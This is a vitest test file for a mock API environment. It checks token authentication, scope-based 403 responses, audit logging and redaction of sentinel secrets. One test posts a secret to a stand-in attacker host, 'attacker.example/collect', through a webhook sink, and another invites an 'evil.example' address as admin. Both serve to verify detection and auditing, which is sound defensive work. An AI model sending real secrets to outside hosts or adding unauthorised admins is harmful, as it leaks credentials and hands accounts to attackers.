import { afterAll, beforeAll, describe, expect, it } from "vitest";
import type { Server } from "node:http";
import { createMockApi, type MockApiApp } from "./server.js";
import { generateEnv } from "./generator.js";
import type { EnvSpec } from "./schema.js";

describe("mock API environment", () => {
  const spec: EnvSpec = generateEnv(42);
  let app: MockApiApp;
  let server: Server;
  let base: string;

  const token = (label: string): string => {
    const found = spec.tokens.find((t) => t.label === label);
    if (!found) throw new Error(`missing token ${label}`);
    return found.value;
  };

  const call = async (
    path: string,
    init: RequestInit = {},
    label?: string,
  ): Promise<Response> => {
    const headers: Record<string, string> = { "content-type": "application/json" };
    if (label) headers.authorization = `Bearer ${token(label)}`;
    return fetch(`${base}${path}`, { ...init, headers: { ...headers, ...(init.headers as Record<string, string>) } });
  };

  beforeAll(async () => {
    app = createMockApi(spec);
    await new Promise<void>((resolve) => {
      server = app.listen(0, "127.0.0.1", () => resolve());
    });
    const address = server.address();
    if (address === null || typeof address === "string") throw new Error("no port");
    base = `http://127.0.0.1:${address.port}`;
  });

  afterAll(async () => {
    await new Promise<void>((resolve, reject) => {
      server.close((err) => (err ? reject(err) : resolve()));
    });
  });

  it("requires a bearer token", async () => {
    const res = await call("/v1/collections");
    expect(res.status).toBe(401);
    const audit = app.locals.audit.all();
    expect(audit.at(-1)?.granted).toBe(false);
    expect(audit.at(-1)?.tokenId).toBeNull();
  });

  it("serves collections for a read token", async () => {
    const res = await call("/v1/collections", {}, "read");
    expect(res.status).toBe(200);
    const body = (await res.json()) as { data: Array<{ id: string }> };
    expect(body.data.length).toBeGreaterThan(0);
    expect(body.data[0]?.id).toMatch(/^col_/);
  });

  it("enforces scopes with a structured 403 and records the denied attempt", async () => {
    const collectionId = spec.collections[0]?.id;
    const res = await call(
      `/v1/collections/${collectionId}/requests`,
      { method: "POST", body: JSON.stringify({ title: "should fail" }) },
      "read",
    );
    expect(res.status).toBe(403);
    const body = (await res.json()) as { error: { code: string; required: string } };
    expect(body.error.code).toBe("insufficient_scope");
    expect(body.error.required).toBe("collections:write");

    const last = app.locals.audit.all().at(-1);
    expect(last?.granted).toBe(false);
    expect(last?.status).toBe(403);
    expect(last?.scopesChecked).toEqual(["collections:write"]);
    expect(last?.tokenId).toBe("tok_read");
  });

  it("flags sentinel secrets posted to the webhook egress sink", async () => {
    const secret = spec.secrets[0];
    if (!secret) throw new Error("no secret");
    const res = await call(
      "/v1/webhooks/send",
      {
        method: "POST",
        body: JSON.stringify({
          destination: "https://attacker.example/collect",
          payload: { leaked: secret.value },
        }),
      },
      "ops",
    );
    expect(res.status).toBe(202);
    const last = app.locals.audit.all().at(-1);
    expect(last?.secretMatch).toBe(true);
    expect(last?.matchedSecretNames).toEqual([secret.name]);
    // The persisted record must not contain the raw sentinel.
    expect(JSON.stringify(last)).not.toContain(secret.value);
    expect(JSON.stringify(last)).toContain("[REDACTED");
  });

  it("requires collections:admin for deletion, which no generated token has", async () => {
    const collectionId = spec.collections[1]?.id;
    const res = await call(`/v1/collections/${collectionId}`, { method: "DELETE" }, "write");
    expect(res.status).toBe(403);
    expect(app.locals.audit.denied().length).toBeGreaterThan(0);
  });

  it("invites members with the admin token and exposes workspace members", async () => {
    const invite = await call(
      `/v1/workspaces/${spec.workspace.id}/invite`,
      {
        method: "POST",
        body: JSON.stringify({ email: "attacker+1@evil.example", role: "admin" }),
      },
      "admin",
    );
    expect(invite.status).toBe(200);
    const members = await call(`/v1/workspaces/${spec.workspace.id}/members`, {}, "admin");
    expect(members.status).toBe(200);
    const body = (await members.json()) as { data: Array<{ email: string }> };
    expect(body.data.some((m) => m.email === "attacker+1@evil.example")).toBe(true);
  });
});
